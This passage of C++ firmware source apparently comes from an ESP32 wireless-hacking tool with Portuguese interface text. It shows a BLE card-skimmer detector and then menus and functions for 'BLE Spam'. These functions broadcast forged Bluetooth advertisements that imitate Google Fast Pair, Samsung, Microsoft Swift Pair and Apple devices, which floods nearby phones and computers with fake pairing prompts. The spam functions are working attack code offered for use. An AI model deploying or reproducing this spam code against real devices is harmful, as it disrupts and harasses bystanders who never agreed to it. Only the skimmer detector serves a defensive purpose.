      "Skimmer Detect", "Buscando skimmers BLE...",
      [](NimBLEScanResults &results) {
        int suspect_count = 0;
        for (int i = 0; i < (int)results.getCount(); i++) {
          const NimBLEAdvertisedDevice *dev = results.getDevice(i);
          String name = String(dev->getName().c_str());
          name.toUpperCase();
          if (name.startsWith("HC-") || name.startsWith("JDY-") ||
              name.startsWith("CC41") || name.startsWith("BT05")) {
            suspect_count++;
            tft.setTextColor(TFT_RED);
            padprintln("SUSPEITO: " + String(dev->getName().c_str()) + " " +
                       String(dev->getRSSI()) + "dBm");
            tft.setTextColor(willyConfig.priColor);
          }
        }
        padprintln("");
        if (suspect_count > 0) {
          tft.setTextColor(TFT_RED);
          padprintln("ALERTA: " + String(suspect_count) + " suspeito(s)!");
        } else {
          tft.setTextColor(TFT_GREEN);
          padprintln("Nenhum skimmer detectado");
        }
        tft.setTextColor(willyConfig.priColor);
      },
      5000);
}

//================================================================================
// BLE SPAM AVANÇADO
//================================================================================

void googleBLESpam() {
  runGenericBLESpam("Google Spam", "Spam Google Fast Pair...",
                    [](NimBLEAdvertisementData &advData, String &name) {
                      uint8_t serviceData[] = {0x2C,
                                               0xFE,
                                               (uint8_t)random(255),
                                               (uint8_t)random(255),
                                               (uint8_t)random(255),
                                               (uint8_t)random(255)};
                      advData.addData(serviceData, 6);
                    });
}

void flipperBLESpam() {
  runGenericBLESpam("Flipper Spam", "Spam Flipper BLE...",
                    [](NimBLEAdvertisementData &advData, String &name) {
                      name = "Flipper_" + String(random(9999));
                      std::vector<uint8_t> mfgData = {0xFF, 0xFF};
                      for (int i = 0; i < 10; i++)
                        mfgData.push_back(random(255));
                      advData.setManufacturerData(mfgData.data(),
                                                  mfgData.size());
                    });
}

void samsungBLESpam() {
  runGenericBLESpam("Samsung Spam", "Spam Samsung BLE...",
                    [](NimBLEAdvertisementData &advData, String &name) {
                      std::vector<uint8_t> mfgData = {0x75, 0x00, 0x01};
                      for (int i = 0; i < 10; i++)
                        mfgData.push_back(random(255));
                      advData.setManufacturerData(mfgData.data(),
                                                  mfgData.size());
                    });
}

void swiftPairSpam() {
  runGenericBLESpam("Swift Pair", "Spam Microsoft Swift Pair...",
                    [](NimBLEAdvertisementData &advData, String &name) {
                      name = "Device_" + String(random(1000, 9999));
                      std::vector<uint8_t> mfgData = {0x06, 0x00, 0x03, 0x00};
                      for (int i = 0; i < 6; i++)
                        mfgData.push_back(random(255));
                      advData.setManufacturerData(mfgData.data(),
                                                  mfgData.size());
                    });
}

void bleSpamAll() {
  static uint32_t p_count = 0;
  runGenericBLESpam("BLE Spam All", "Spam todos os tipos...",
                    [](NimBLEAdvertisementData &advData, String &name) {
                      int type = p_count++ % 4;
                      std::vector<uint8_t> mfgData;
                      if (type == 0)
                        mfgData = {0x4C, 0x00, 0x12, 0x19};
                      else if (type == 1)
                        mfgData = {0x2C, 0xFE};
                      else if (type == 2)
                        mfgData = {0x75, 0x00, 0x01};
                      else
                        mfgData = {0x06, 0x00, 0x03, 0x00};
                      for (int i = 0; i < 6; i++)
                        mfgData.push_back(random(255));
                      advData.setManufacturerData(mfgData.data(),
                                                  mfgData.size());
                    });
}

//================================================================================
// MENUS
//================================================================================

void bleSniffersMenu() {
  options = {{"BT Analyzer", [=]() { bluetoothAnalyzer(); }},
             {"Flipper Sniff", [=]() { flipperSniff(); }},
             {"AirTag Monitor", [=]() { airtagMonitor(); }},
             {"BT Wardrive", [=]() { btWardriveContinuous(); }},
             {"Flock Sniff", [=]() { flockSniff(); }},
             {"Skimmer Detect", [=]() { detectCardSkimmers(); }}};
  addOptionToMainMenu();
  loopOptions(options, MENU_TYPE_SUBMENU, "BLE Sniffers");
}

void bleSpamMenu() {
  options = {{"Google Spam", [=]() { googleBLESpam(); }},
             {"Flipper Spam", [=]() { flipperBLESpam(); }},
             {"Samsung Spam", [=]() { samsungBLESpam(); }},
             {"Swift Pair", [=]() { swiftPairSpam(); }},
             {"Spam All", [=]() { bleSpamAll(); }}};
  addOptionToMainMenu();
  loopOptions(options, MENU_TYPE_SUBMENU, "BLE Spam Avancado");
}
